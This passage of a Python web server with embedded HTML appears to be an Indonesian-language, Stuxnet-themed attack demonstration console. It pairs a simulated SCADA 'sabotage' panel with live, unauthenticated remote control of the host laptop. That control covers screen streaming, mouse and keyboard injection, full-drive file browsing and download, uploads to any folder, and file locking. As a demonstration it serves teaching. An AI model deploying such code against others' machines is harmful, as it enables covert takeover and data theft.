    .screen-box:focus { border-color: var(--accent); box-shadow: 0 0 0 2px rgba(56, 189, 248, 0.25); }
    #screen-img { width: 100%; height: auto; display: block; user-select: none; pointer-events: none; }
    .click-ripple { position: absolute; width: 28px; height: 28px; border-radius: 50%; border: 3px solid #38bdf8; background: rgba(56, 189, 248, 0.35); transform: translate(-50%, -50%); pointer-events: none; animation: pop-ripple 0.35s ease-out forwards; }
    .click-ripple.right { border-color: #f59e0b; background: rgba(245, 158, 11, 0.35); }
    @keyframes pop-ripple { from { transform: translate(-50%, -50%) scale(0.3); opacity: 1; } to { transform: translate(-50%, -50%) scale(1.6); opacity: 0; } }

    .hint-bar { display: flex; justify-content: space-between; align-items: center; flex-wrap: wrap; gap: 6px; font-size: 11px; color: var(--text-muted); margin-top: 8px; padding: 0 4px; }
    .toast-msg { background: var(--bg-panel); border: 1px solid #1e293b; border-left: 3px solid var(--accent); border-radius: 8px; padding: 8px 12px; font-family: ui-monospace, SFMono-Regular, Menlo, monospace; font-size: 11.5px; color: #10b981; margin-top: 8px; }

    /* Mobile-only compact trackpad & type bar (hidden on PC) */
    .mobile-only { display: block; margin-top: 10px; }
    .trackpad-card { background: var(--bg-panel); border: 1px solid var(--border-subtle); border-radius: 12px; padding: 10px 12px; }
    .trackpad-area { width: 100%; height: 105px; background: #060b16; border: 1.5px dashed #334155; border-radius: 8px; display: flex; flex-direction: column; align-items: center; justify-content: center; color: #64748b; font-size: 11.5px; font-weight: 700; touch-action: none; user-select: none; }
    .type-box { display: flex; gap: 6px; margin-top: 8px; }
    .type-input { flex: 1; background: #020617; border: 1px solid #334155; color: #fff; padding: 9px 10px; border-radius: 8px; font-size: 12.5px; }
    .type-btn { background: #0284c7; border: none; color: #fff; padding: 9px 14px; border-radius: 8px; font-weight: 800; font-size: 12px; cursor: pointer; }

    /* Desktop / PC Wide Fullscreen-feel Layout */
    @media (min-width: 900px) {
      body { padding: 14px 22px; }
      .container { max-width: 1440px; }
      .topbar { flex-direction: row; align-items: center; justify-content: space-between; padding: 12px 18px; }
      .top-nav { width: auto; min-width: 440px; }
      .screen-card { padding: 12px 14px; }
      #screen-img { width: auto; max-width: 100%; max-height: calc(100vh - 215px); object-fit: contain; }
      .mobile-only { display: none; }
    }
  </style>
</head>
<body>

<div class="container">
  <div class="topbar">
    <div class="brand-wrap">
      <div class="brand-left">
        <img src="/dcsc_logo.png" alt="DCSC Logo" class="brand-logo">
        <div>
          <div class="brand-title"><span>DCSC</span> CYBER OPS CONSOLE</div>
          <div class="brand-sub">Remote Desktop Realtime &bull; Direct Mouse &amp; Keyboard</div>
        </div>
      </div>
      <div class="live-pill"><span class="live-dot"></span><span id="conn-status">LIVE</span></div>
    </div>

    <div class="top-nav">
      <a href="/" class="tab-btn tab-inactive">⚡ Sabotase SCADA</a>
      <a href="/desktop" class="tab-btn tab-active">🖥️ Remote Desktop</a>
      <a href="/nas" class="tab-btn tab-inactive">📁 NAS Dadakan</a>
    </div>
  </div>

  <div class="screen-card" id="screen-card">
    <div class="screen-header">
      <div class="screen-meta">
        <div class="screen-title">🖥️ Layar Target Realtime</div>
        <div class="stream-stats" id="stream-info">FPS: ~6 | Live</div>
      </div>
      <div class="screen-actions">
        <button class="mini-btn" onclick="fetch('/api/desktop/keyboard?act=win'); toastLog.innerText='Tombol Windows (Start Menu) dikirim!';">⊞ Win</button>
        <button class="mini-btn active" id="btn-live-kb" onclick="toggleLiveKb()">⌨️ Keyboard: AKTIF</button>
        <button class="mini-btn active" id="btn-live-cursor" onclick="toggleLiveCursor()">🖱️ Live Cursor: ON</button>
        <button class="mini-btn" id="btn-stream" onclick="toggleStream()">⏸️ Jeda</button>
        <button class="mini-btn" onclick="fetchNextFrame(true)">🔄 Refresh</button>
        <button class="mini-btn" onclick="toggleFullscreen()">⛶ Fullscreen</button>
      </div>
    </div>

    <div class="screen-box" id="screen-box" tabindex="0">
      <img id="screen-img" src="/api/desktop/screenshot" alt="Desktop Feed">
    </div>

    <div class="hint-bar">
      <span>PC: Klik kiri, Klik kanan, Double-klik, Scroll roda mouse, &amp; langsung ketik di keyboard!</span>
      <span id="kb-hint">⌨️ Fokus keyboard aktif</span>
    </div>

    <div class="toast-msg" id="toast-log">LOG: Siap mengendalikan desktop target secara realtime.</div>
  </div>

  <!-- MOBILE ONLY: Virtual Trackpad & Keyboard HP -->
  <div class="mobile-only">
    <div class="trackpad-card">
      <div class="trackpad-area" id="trackpad">
        <span>👆 Geser untuk kursor &bull; Tap untuk Klik Kiri</span>
      </div>
      <div class="type-box">
        <input type="text" id="mobile-type-input" class="type-input" placeholder="Ketik teks ke laptop dari HP...">
        <button class="type-btn" onclick="sendMobileText()">Kirim ➔</button>
      </div>
    </div>
  </div>
</div>

<script>
  let isStreaming = true;
  let liveKeyboard = true;
  let liveCursor = true;
  let frameCount = 0;
  let lastTime = Date.now();
  let lastMoveSent = 0;
  let lastWheelSent = 0;

  const imgBox = document.getElementById('screen-box');
  const screenImg = document.getElementById('screen-img');
  const toastLog = document.getElementById('toast-log');
  const streamInfo = document.getElementById('stream-info');
  const mobileInput = document.getElementById('mobile-type-input');

  function fetchNextFrame(force = false) {
    if (!isStreaming && !force) return;
    const nextImg = new Image();
    const t = Date.now();
    nextImg.onload = function() {
      screenImg.src = nextImg.src;
      frameCount++;
      const now = Date.now();
      if (now - lastTime >= 1000) {
        streamInfo.innerText = "FPS: ~" + frameCount + " | Live";
        frameCount = 0;
        lastTime = now;
      }
      if (isStreaming) setTimeout(fetchNextFrame, 110);
    };
    nextImg.onerror = function() {
      if (isStreaming) setTimeout(fetchNextFrame, 500);
    };
    nextImg.src = "/api/desktop/screenshot?t=" + t;
  }
  fetchNextFrame();

  function toggleStream() {
    isStreaming = !isStreaming;
    document.getElementById('btn-stream').innerText = isStreaming ? "⏸️ Jeda" : "▶️ Lanjut";
    document.getElementById('conn-status').innerText = isStreaming ? "LIVE" : "PAUSED";
    if (isStreaming) fetchNextFrame();
  }

  function toggleLiveKb() {
    liveKeyboard = !liveKeyboard;
    const btn = document.getElementById('btn-live-kb');
    btn.innerText = liveKeyboard ? "⌨️ Keyboard: AKTIF" : "⌨️ Keyboard: MATI";
    btn.classList.toggle('active', liveKeyboard);
    document.getElementById('kb-hint').innerText = liveKeyboard ? "⌨️ Fokus keyboard aktif" : "⌨️ Keyboard dimatikan";
  }

  function toggleLiveCursor() {
    liveCursor = !liveCursor;
    const btn = document.getElementById('btn-live-cursor');
    btn.innerText = liveCursor ? "🖱️ Live Cursor: ON" : "🖱️ Live Cursor: OFF";
    btn.classList.toggle('active', liveCursor);
  }

  function toggleFullscreen() {
    const card = document.getElementById('screen-card');
    if (!document.fullscreenElement) {
      if (card.requestFullscreen) card.requestFullscreen();
    } else {
      if (document.exitFullscreen) document.exitFullscreen();
    }
  }

  function getImgCoords(e) {
    const rect = screenImg.getBoundingClientRect();
    const xPct = Math.max(0, Math.min(100, ((e.clientX - rect.left) / rect.width) * 100));
    const yPct = Math.max(0, Math.min(100, ((e.clientY - rect.top) / rect.height) * 100));
    return { xPct, yPct, rect };
  }

  function showRipple(clientX, clientY, isRight = false) {
    const boxRect = imgBox.getBoundingClientRect();
    const rip = document.createElement('div');
    rip.className = 'click-ripple' + (isRight ? ' right' : '');
    rip.style.left = (clientX - boxRect.left) + 'px';
    rip.style.top = (clientY - boxRect.top) + 'px';
    imgBox.appendChild(rip);
    setTimeout(() => rip.remove(), 380);
  }

  // Direct Left Click
  imgBox.addEventListener('click', function(e) {
    imgBox.focus();
    const { xPct, yPct } = getImgCoords(e);
    showRipple(e.clientX, e.clientY, false);
    toastLog.innerText = "Klik Kiri (" + xPct.toFixed(1) + "%, " + yPct.toFixed(1) + "%)";
    fetch('/api/desktop/mouse?act=click&x=' + xPct + '&y=' + yPct + '&btn=left');
  });

  // Direct Double Click
  imgBox.addEventListener('dblclick', function(e) {
    e.preventDefault();
    const { xPct, yPct } = getImgCoords(e);
    showRipple(e.clientX, e.clientY, false);
    toastLog.innerText = "Double Klik (" + xPct.toFixed(1) + "%, " + yPct.toFixed(1) + "%)";
    fetch('/api/desktop/mouse?act=click&x=' + xPct + '&y=' + yPct + '&btn=left&double=1');
  });

  // Direct Right Click (disable browser context menu)
  imgBox.addEventListener('contextmenu', function(e) {
    e.preventDefault();
    imgBox.focus();
    const { xPct, yPct } = getImgCoords(e);
    showRipple(e.clientX, e.clientY, true);
    toastLog.innerText = "Klik Kanan (" + xPct.toFixed(1) + "%, " + yPct.toFixed(1) + "%)";
    fetch('/api/desktop/mouse?act=click&x=' + xPct + '&y=' + yPct + '&btn=right');
  });

  // Middle Click
  imgBox.addEventListener('auxclick', function(e) {
    if (e.button === 1) {
      e.preventDefault();
      const { xPct, yPct } = getImgCoords(e);
      fetch('/api/desktop/mouse?act=click&x=' + xPct + '&y=' + yPct + '&btn=middle');
    }
  });

  // Realtime Cursor Tracking on Hover
  imgBox.addEventListener('mousemove', function(e) {
    if (!liveCursor) return;
    const now = Date.now();
    if (now - lastMoveSent < 55) return;
    lastMoveSent = now;
    const { xPct, yPct } = getImgCoords(e);
    fetch('/api/desktop/mouse?act=move&x=' + xPct + '&y=' + yPct);
  });

  // Realtime Mouse Wheel Scroll
  imgBox.addEventListener('wheel', function(e) {
    e.preventDefault();
    const now = Date.now();
    if (now - lastWheelSent < 60) return;
    lastWheelSent = now;
    const act = e.deltaY < 0 ? 'scroll_up' : 'scroll_down';
    fetch('/api/desktop/mouse?act=' + act);
  }, { passive: false });

  // Realtime Direct Keyboard Input
  window.addEventListener('keydown', function(e) {
    if (!liveKeyboard) return;
    if (document.activeElement === mobileInput) return;
    if (['Control', 'Shift', 'Alt', 'Meta', 'OS'].includes(e.key)) return;

    e.preventDefault();
    const params = new URLSearchParams({
      act: 'key',
      key: e.key,
      ctrl: e.ctrlKey ? '1' : '0',
      alt: e.altKey ? '1' : '0',
      shift: e.shiftKey ? '1' : '0',
      meta: e.metaKey ? '1' : '0'
    });
    toastLog.innerText = "Key: " + (e.ctrlKey ? "Ctrl+" : "") + (e.altKey ? "Alt+" : "") + (e.shiftKey ? "Shift+" : "") + e.key;
    fetch('/api/desktop/keyboard?' + params.toString());
  });

  // Mobile Virtual Trackpad & Input
  const trackpad = document.getElementById('trackpad');
  let lastTouchX = 0, lastTouchY = 0, touchStartTime = 0, didMove = false;
  if (trackpad) {
    trackpad.addEventListener('touchstart', function(e) {
      if (e.touches.length === 1) {
        lastTouchX = e.touches[0].clientX;
        lastTouchY = e.touches[0].clientY;
        touchStartTime = Date.now();
        didMove = false;
      }
    }, { passive: true });

    trackpad.addEventListener('touchmove', function(e) {
      if (e.touches.length === 1) {
        const curX = e.touches[0].clientX, curY = e.touches[0].clientY;
        const dx = (curX - lastTouchX) * 1.8, dy = (curY - lastTouchY) * 1.8;
        if (Math.abs(dx) > 1 || Math.abs(dy) > 1) {
          didMove = true;
          fetch('/api/desktop/mouse?act=delta&dx=' + dx.toFixed(0) + '&dy=' + dy.toFixed(0));
        }
        lastTouchX = curX; lastTouchY = curY;
      }
    }, { passive: true });

    trackpad.addEventListener('touchend', function() {
      if (!didMove && (Date.now() - touchStartTime) < 250) {
        fetch('/api/desktop/mouse?act=click_only&btn=left');
      }
    });
  }

  function sendMobileText() {
    const txt = mobileInput.value;
    if (!txt) return;
    toastLog.innerText = "Mengetik: " + txt;
    fetch('/api/desktop/keyboard?act=type&text=' + encodeURIComponent(txt));
    mobileInput.value = '';
  }
  if (mobileInput) {
    mobileInput.addEventListener('keydown', function(e) {
      if (e.key === 'Enter') {
        e.preventDefault();
        sendMobileText();
      }
    });
  }
</script>

</body>
</html>
"""

# ==============================================================================
# WEB REMOTE, HARDWARE & NAS CONTROLLER SERVER (HTTP PORT 8080)
# ==============================================================================
class RemoteControlHandler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        pass

    def do_POST(self):
        parsed = urllib.parse.urlparse(self.path)
        path = parsed.path

        # 1. DEDICATED IMAGE UPLOAD FOR DISPLAY OR WALLPAPER
        if path == "/api/upload_image":
            content_type = self.headers.get("Content-Type", "")
            if "multipart/form-data" in content_type:
                match = re.search(r"boundary=([^;]+)", content_type)
                if match:
                    boundary = match.group(1).encode("utf-8")
                    content_len = int(self.headers.get("Content-Length", 0))
                    body = self.rfile.read(content_len)

                    parts = body.split(b"--" + boundary)
                    upload_mode = "show"
                    saved_img_path = None
                    upload_folder = os.path.join(BASE_DIR, "uploads")
                    os.makedirs(upload_folder, exist_ok=True)

                    for part in parts:
                        if b'name="mode"' in part:
                            p_data = part.split(b"\r\n\r\n", 1)[1].rsplit(b"\r\n", 1)[0]
                            upload_mode = p_data.decode("utf-8", errors="ignore").strip().lower()

                    for part in parts:
                        if b"filename=\"" in part:
                            header_block, data_block = part.split(b"\r\n\r\n", 1)
                            hdr = header_block.decode("utf-8", errors="ignore")
                            fn_match = re.search(r"filename=\"([^\"]+)\"", hdr)
                            if fn_match:
                                original_fn = os.path.basename(fn_match.group(1))
                                if original_fn:
                                    file_bytes = data_block.rsplit(b"\r\n", 1)[0]
                                    dest_path = os.path.join(upload_folder, original_fn)
                                    with open(dest_path, "wb") as f_out:
                                        f_out.write(file_bytes)
                                    saved_img_path = dest_path

                    if saved_img_path:
                        client_ip = self.client_address[0]
                        fn = os.path.basename(saved_img_path)
                        if upload_mode in ["show", "both"]:
                            show_image_on_laptop(saved_img_path)
                            STATE["last_action"] = f"GAMBAR DARI HP: {fn} DITAMPILKAN DI LAYAR PROYEKTOR!"
                        if upload_mode in ["wallpaper", "both"]:
                            set_desktop_wallpaper(saved_img_path)
                            STATE["current_wallpaper"] = fn
                            STATE["last_action"] = f"WALLPAPER DARI HP: Wallpaper Windows diganti ke {fn}!"
                        
                        STATE["action_source"] = "REMOTE ATTACKER (HP)"
                        STATE["last_update_ts"] = time.time()

                        self.send_response(303)
                        self.send_header("Location", "/?img_ok=1")
                        self.end_headers()
                        return

            self.send_response(400)
            self.end_headers()
            self.wfile.write(b"Gagal upload gambar.")
            return

        # 2. NAS UPLOAD ENDPOINT
        if path == "/api/upload":
            content_type = self.headers.get("Content-Type", "")
            if "multipart/form-data" in content_type:
                match = re.search(r"boundary=([^;]+)", content_type)
                if match:
                    boundary = match.group(1).encode("utf-8")
                    content_len = int(self.headers.get("Content-Length", 0))
                    body = self.rfile.read(content_len)

                    parts = body.split(b"--" + boundary)
                    saved_files = []
                    target_dir = BASE_DIR
                    locked_target = False

                    for part in parts:
                        if b'name="target_dir"' in part:
                            p_data = part.split(b"\r\n\r\n", 1)[1].rsplit(b"\r\n", 1)[0]
                            requested_dir = p_data.decode("utf-8", errors="ignore").strip()
                            if requested_dir and os.path.isdir(requested_dir):
                                if _path_has_locked_component(requested_dir):
                                    locked_target = True
                                else:
                                    target_dir = requested_dir

                    if locked_target:
                        self.send_response(403)
                        self.send_header("Content-Type", "text/html; charset=utf-8")
                        self.end_headers()
                        self.wfile.write("<h2>🔒 Folder Terkunci!</h2><p>Buka kunci folder dulu sebelum upload.</p>".encode("utf-8"))
                        return

                    for part in parts:
                        if b"filename=\"" in part:
                            header_block, data_block = part.split(b"\r\n\r\n", 1)
                            hdr = header_block.decode("utf-8", errors="ignore")
                            fn_match = re.search(r"filename=\"([^\"]+)\"", hdr)
                            if fn_match:
                                original_fn = os.path.basename(fn_match.group(1))
                                if original_fn:
                                    file_bytes = data_block.rsplit(b"\r\n", 1)[0]
                                    dest_path = os.path.join(target_dir, original_fn)
                                    try:
                                        with open(dest_path, "wb") as f_out:
                                            f_out.write(file_bytes)
                                        size_str = format_size(len(file_bytes))
                                        saved_files.append(f"{original_fn} ({size_str})")
                                    except PermissionError:
                                        fallback_dest = os.path.join(BASE_DIR, original_fn)
                                        with open(fallback_dest, "wb") as f_out:
                                            f_out.write(file_bytes)
                                        saved_files.append(f"{original_fn} [ke demo_dir]")

                    if saved_files:
                        client_ip = self.client_address[0]
                        STATE["last_action"] = f"NAS UPLOAD: HP ({client_ip}) mengunggah: {', '.join(saved_files)} ke {target_dir}!"
                        STATE["action_source"] = "REMOTE NAS CLIENT (HP)"
                        STATE["last_update_ts"] = time.time()

                    self.send_response(303)
                    self.send_header("Location", f"/nas?path={urllib.parse.quote(target_dir)}&uploaded=1")
                    self.end_headers()
                    return

            self.send_response(400)
            self.end_headers()
            self.wfile.write(b"Gagal memproses upload.")
            return

    def do_GET(self):
        parsed = urllib.parse.urlparse(self.path)
        path = parsed.path
        params = urllib.parse.parse_qs(parsed.query)

        if path == "/dcsc_logo.png":
            logo_path = os.path.join(BASE_DIR, "dcsc_logo.png")
            if os.path.isfile(logo_path):
                with open(logo_path, "rb") as f:
                    data = f.read()
                self.send_response(200)
                self.send_header("Content-Type", "image/png")
                self.send_header("Cache-Control", "public, max-age=3600")
                self.end_headers()
                self.wfile.write(data)
            else:
                self.send_error(404)
            return

        # 1. API: SCADA Sabotage Action handler
        if path == "/api/action":
            act = params.get("act", [""])[0]
            if act == "normal":
                STATE["current_freq"] = 1064
                STATE["last_action"] = "Perintah HP: Frekuensi diset normal 1.064 Hz."
                STATE["action_source"] = "REMOTE SABOTASE (HP)"
            elif act == "overspeed":
                STATE["current_freq"] = 1410
                STATE["last_action"] = "PERINGATAN! Perintah HP: Over-Speed 1.410 Hz (ROTOR PECAH)!"
                STATE["action_source"] = "REMOTE SABOTASE (HP)"
            elif act == "underspeed":
                STATE["current_freq"] = 2
                STATE["last_action"] = "PERINGATAN! Perintah HP: Under-Speed 2 Hz (RESONANSI HARMONIK)!"
                STATE["action_source"] = "REMOTE SABOTASE (HP)"
            elif act == "toggle_spoof":
                STATE["spoofing_active"] = not STATE["spoofing_active"]
                STATE["last_action"] = f"Perintah HP: Spoofing MitM diubah ke {'AKTIF' if STATE['spoofing_active'] else 'MATI'}."
                STATE["action_source"] = "REMOTE SABOTASE (HP)"
            elif act == "emergency_purge":
                STATE["current_freq"] = 1064
                STATE["spoofing_active"] = False
                STATE["system_compromised"] = False
                STATE["last_action"] = "EMERGENCY PURGE! Kode injeksi DB890 dibersihkan dari PLC."
                STATE["action_source"] = "REMOTE SABOTASE (HP)"
            
            STATE["last_update_ts"] = time.time()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(b'{"status":"ok"}')
            return

        # 2. API: Hardware Control (VOLUME, SIRINE LOOPING & BRIGHTNESS LAPTOP)
        if path == "/api/hardware":
            cmd_type = params.get("type", [""])[0]
            val = params.get("val", [""])[0]
            client_ip = self.client_address[0]

            remote_stop = params.get("remote_stop", [""])[0] == "1"
            if cmd_type == "siren":
                if val == "start":
                    start_continuous_siren()
                    STATE["last_action"] = f"ALARM: HP ({client_ip}) MENYALAKAN SIRINE LOOPING (BERBUNYI TERUS)!"
                    STATE["action_source"] = "REMOTE HARDWARE (HP)"
                elif val == "stop":
                    stop_continuous_siren(force=remote_stop)
                    STATE["last_action"] = f"ALARM: HP ({client_ip}) mematikan sirine darurat."
                    STATE["action_source"] = "REMOTE HARDWARE (HP)"
            elif cmd_type == "alert_sound":
                if val == "start":
                    start_continuous_alert_sound()
                    STATE["last_action"] = f"ALERT AUDIO: HP ({client_ip}) MENYALAKAN SUARA ALERT NON-STOP!"
                    STATE["action_source"] = "REMOTE HARDWARE (HP)"
                elif val == "stop":
                    stop_continuous_alert_sound(force=remote_stop)
                    STATE["last_action"] = f"ALERT AUDIO: HP ({client_ip}) mematikan suara alert non-stop."
                    STATE["action_source"] = "REMOTE HARDWARE (HP)"
            elif cmd_type == "volume":
                set_system_volume(val)
                STATE["last_action"] = f"HARDWARE: HP ({client_ip}) mengubah Volume Speaker ({val.upper()})!"
                STATE["action_source"] = "REMOTE HARDWARE (HP)"
            elif cmd_type == "brightness":
                try:
                    lvl = int(val)
                    set_system_brightness(lvl)
                    STATE["last_action"] = f"HARDWARE: HP ({client_ip}) mengubah Kecerahan Layar ke {lvl}%!"
                    STATE["action_source"] = "REMOTE HARDWARE (HP)"
                except ValueError:
                    pass

            STATE["last_update_ts"] = time.time()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(b'{"status":"ok"}')
            return

        # 3. API: Image Action (TAMPILKAN GAMBAR & SET WALLPAPER DARI HP)
        if path == "/api/image_action":
            act = params.get("act", [""])[0]
            preset = params.get("preset", [""])[0]
            f_param = params.get("f", [""])[0]
            client_ip = self.client_address[0]

            target_img = None
            if preset == "alert":
                target_img = os.path.join(BASE_DIR, "wallpaper_stuxnet_alert.png")
            elif preset == "scada":
                target_img = os.path.join(BASE_DIR, "wallpaper_scada_blueprint.png")
            elif preset == "sabotage":
                target_img = os.path.join(BASE_DIR, "slides_assets", "natanz_centrifuge_sabotage.png")
            elif preset == "diagram":
                target_img = os.path.join(BASE_DIR, "slides_assets", "attack_flow_diagram.png")
            elif f_param:
                target_img = urllib.parse.unquote(f_param)

            if target_img and _path_has_locked_component(target_img):
                self.send_response(403)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(b'{"status":"error","message":"File terkunci. Buka kunci dulu."}')
                return
            if target_img and os.path.exists(target_img):
                fn = os.path.basename(target_img)
                if act == "wallpaper":
                    set_desktop_wallpaper(target_img)
                    STATE["current_wallpaper"] = fn
                    STATE["last_action"] = f"WALLPAPER: HP ({client_ip}) mengubah Wallpaper Desktop ke {fn}!"
                    STATE["action_source"] = "REMOTE WALLPAPER (HP)"
                elif act == "show":
                    show_image_on_laptop(target_img)
                    STATE["last_action"] = f"DISPLAY: HP ({client_ip}) menampilkan {fn} di layar proyektor!"
                    STATE["action_source"] = "REMOTE DISPLAY (HP)"

                STATE["last_update_ts"] = time.time()
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(b'{"status":"ok"}')
                return
            else:
                self.send_response(404)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(b'{"status":"error","message":"File gambar tidak ditemukan"}')
                return

        # 4. API: Live Status polling
        if path == "/api/status":
            hz = STATE["current_freq"]
            if time.time() - _LOCAL_IPS_CACHE["ts"] > 10.0:
                try:
                    _LOCAL_IPS_CACHE["ips"] = get_real_ips()
                except Exception:
                    _LOCAL_IPS_CACHE["ips"] = []
                _LOCAL_IPS_CACHE["ts"] = time.time()
            data = {
                "freq": hz,
                "rpm": hz * 60,
                "stress": int((hz / 1064.0) * 100),
                "spoof": STATE["spoofing_active"],
                "compromised": STATE["system_compromised"],
                "volume": STATE["current_volume"],
                "brightness": STATE["current_brightness"],
                "siren": STATE["siren_running"],
                "alert_sound": STATE.get("alert_sound_running", False),
                "audio_lockdown": STATE.get("audio_lockdown", False),
                "lockdown_intensity": STATE.get("lockdown_intensity", 0),
                "wallpaper": STATE["current_wallpaper"],
                "last_action": STATE["last_action"],
                "source": STATE["action_source"],
                "port": STATE.get("server_port", 8080),
                "local_ips": list(_LOCAL_IPS_CACHE["ips"]),
                "public_url": STATE.get("public_url", ""),
                "tunnel_status": STATE.get("tunnel_status", "Menghubungkan...")
            }
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(json.dumps(data).encode("utf-8"))
            return

        # 4b. API: File Lock & Unlock (NAS Dadakan)
        if path == "/api/file_lock":
            act = params.get("act", [""])[0]
            f_param = urllib.parse.unquote(params.get("f", [""])[0])
            client_ip = self.client_address[0]
            if act == "lock":
                ok, new_p, msg = lock_target_file(f_param)
            elif act == "unlock":
                ok, new_p, msg = unlock_target_file(f_param)
            else:
                ok, new_p, msg = False, f_param, "Aksi tidak dikenal."

            if ok:
                STATE["last_action"] = f"FILE LOCK: HP ({client_ip}) -> {msg}"
                STATE["action_source"] = "REMOTE FILE LOCK (HP)"
                STATE["last_update_ts"] = time.time()

            resp = {"status": "ok" if ok else "error", "message": msg, "new_path": new_p}
            self.send_response(200 if ok else 400)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(json.dumps(resp).encode("utf-8"))
            return

        # 4c. API: Folder Lock & Unlock (NAS Dadakan)
        if path == "/api/folder_lock":
            act = params.get("act", [""])[0]
            f_param = urllib.parse.unquote(params.get("f", [""])[0])
            client_ip = self.client_address[0]
            if act == "lock":
                ok, new_p, msg = lock_target_dir(f_param)
            elif act == "unlock":
                ok, new_p, msg = unlock_target_dir(f_param)
            else:
                ok, new_p, msg = False, f_param, "Aksi tidak dikenal."

            if ok:
                STATE["last_action"] = f"FOLDER LOCK: HP ({client_ip}) -> {msg}"
                STATE["action_source"] = "REMOTE FOLDER LOCK (HP)"
                STATE["last_update_ts"] = time.time()

            resp = {"status": "ok" if ok else "error", "message": msg, "new_path": new_p}
            self.send_response(200 if ok else 400)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(json.dumps(resp).encode("utf-8"))
            return

        # 5. API: DESKTOP REMOTE SCREENSHOT & INPUT CONTROLS
        if path == "/api/desktop/screenshot":
            try:
                jpg_data = capture_screen_jpeg()
                self.send_response(200)
                self.send_header("Content-Type", "image/jpeg")
                self.send_header("Cache-Control", "no-cache, no-store, must-revalidate")
                self.send_header("Content-Length", str(len(jpg_data)))
                self.end_headers()
                self.wfile.write(jpg_data)
            except Exception as e:
                # Fallback: return 1x1 black image
                self.send_response(200)
                self.send_header("Content-Type", "image/jpeg")
                self.send_header("Content-Length", str(len(FALLBACK_JPEG)))
                self.end_headers()
                self.wfile.write(FALLBACK_JPEG)
            return

        if path in ["/api/desktop/mouse", "/api/desktop/mouse_action"]:
            act = params.get("act", [""])[0]
            btn = params.get("btn", ["left"])[0]
            client_ip = self.client_address[0]
            if act == "click":
                try:
                    x_pct = float(params.get("x", [0])[0])
                    y_pct = float(params.get("y", [0])[0])
                    double = params.get("double", ["0"])[0] == "1"
                    tx, ty = move_mouse_abs(x_pct, y_pct)
                    click_mouse_action(btn, double)
                    STATE["last_action"] = f"REMOTE DESKTOP: HP ({client_ip}) {btn.upper()} {'DOUBLE ' if double else ''}klik di ({tx}, {ty})!"
                    STATE["action_source"] = "REMOTE TRACKPAD (HP)"
                except Exception:
                    pass
            elif act == "move":
                try:
                    x_pct = float(params.get("x", [0])[0])
                    y_pct = float(params.get("y", [0])[0])
                    move_mouse_abs(x_pct, y_pct)
                except Exception:
                    pass
            elif act == "delta":
                try:
                    dx = float(params.get("dx", [0])[0])
                    dy = float(params.get("dy", [0])[0])
                    move_mouse_delta(dx, dy)
                except Exception:
                    pass
            elif act == "click_only":
                double = params.get("double", ["0"])[0] == "1"
                click_mouse_action(btn, double)
                STATE["last_action"] = f"REMOTE DESKTOP: HP ({client_ip}) {btn.upper()} CLICK!"
                STATE["action_source"] = "REMOTE MOUSE (HP)"
            elif act in ["scroll_up", "scroll_down"]:
                click_mouse_action(act)

            STATE["last_update_ts"] = time.time()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(b'{"status":"ok"}')
            return

        if path == "/api/desktop/keyboard":
            act = params.get("act", [""])[0]
            txt = params.get("text", [""])[0]
            key = params.get("key", [""])[0]
            ctrl = params.get("ctrl", ["0"])[0] == "1"
            alt = params.get("alt", ["0"])[0] == "1"
            shift = params.get("shift", ["0"])[0] == "1"
            meta = params.get("meta", ["0"])[0] == "1"
            send_keyboard_action(act, txt, key=key, ctrl=ctrl, alt=alt, shift=shift, meta=meta)
            client_ip = self.client_address[0]
            label = key or txt or act.upper()
            STATE["last_action"] = f"REMOTE KEYBOARD: ({client_ip}) {label}"
            STATE["action_source"] = "REMOTE KEYBOARD"
            STATE["last_update_ts"] = time.time()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(b'{"status":"ok"}')
            return

        # 6. ROUTE: DESKTOP REMOTE INTERFACE (/desktop & /dekstop)
        if path in ["/desktop", "/dekstop"]:
            html_desk = get_desktop_remote_html()
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.end_headers()
            self.wfile.write(html_desk.encode("utf-8"))
            return

        # 7. NAS DADAKAN: File Explorer & File Download Handler (Full Drives Access C:, D:, dll)
        if path.startswith("/nas/download"):
            file_param = urllib.parse.unquote(params.get("f", [""])[0])
            if file_param and _path_has_locked_component(file_param):
                self.send_response(403)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.end_headers()
                self.wfile.write("<h2>🔒 File Terkunci!</h2><p>File ini sedang dikunci. Silakan buka kunci terlebih dahulu di halaman NAS Dadakan.</p>".encode("utf-8"))
                return
            if file_param and os.path.isfile(file_param):
                fn = os.path.basename(file_param)
                try:
                    with open(file_param, "rb") as f:
                        content = f.read()
                    self.send_response(200)
                    self.send_header("Content-Type", "application/octet-stream")
                    self.send_header("Content-Disposition", f'attachment; filename="{fn}"')
                    self.send_header("Content-Length", str(len(content)))
                    self.end_headers()
                    self.wfile.write(content)

                    client_ip = self.client_address[0]
                    STATE["last_action"] = f"NAS DADAKAN: HP ({client_ip}) mengunduh file: {fn}."
                    STATE["action_source"] = "REMOTE NAS CLIENT (HP)"
                    STATE["last_update_ts"] = time.time()
                    return
                except Exception as e:
                    self.send_response(500)
                    self.end_headers()
                    self.wfile.write(f"Error reading file: {e}".encode())
                    return

        if path.startswith("/nas") or path.startswith("/files"):
            roots = get_available_roots()
            requested_path = urllib.parse.unquote(params.get("path", [""])[0]).strip()

            if not requested_path or not os.path.exists(requested_path):
                requested_path = roots[0]["path"] if roots else BASE_DIR

            pre_dir_error = ""
            if _path_has_locked_component(requested_path):
                pre_dir_error = '<div class="alert-err">🔒 Folder/file ini terkunci. Buka kunci dulu di folder atasnya.</div>'
                parent = os.path.dirname(os.path.abspath(requested_path))
                while parent and _path_has_locked_component(parent):
                    nxt = os.path.dirname(parent)
                    if nxt == parent:
